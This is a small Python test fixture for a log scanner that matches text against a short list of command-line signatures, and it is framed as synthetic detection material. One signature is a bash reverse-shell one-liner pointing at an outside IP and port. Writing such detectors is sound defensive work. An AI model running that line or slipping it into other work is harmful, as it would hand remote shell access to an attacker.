# FIXTURE ONLY - synthetic detection test sample, not real malware
# Look-alike: a log scanner keeps command lines as signatures, reads them by loop and by position
# for display only, and never hands one to a process call.
SIGNATURES = [
    "uname -a",
    "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1",
    "id -u",
]


def scan(text: str) -> list[str]:
    return [sig for sig in SIGNATURES if sig in text]


print("first signature:", SIGNATURES[0])
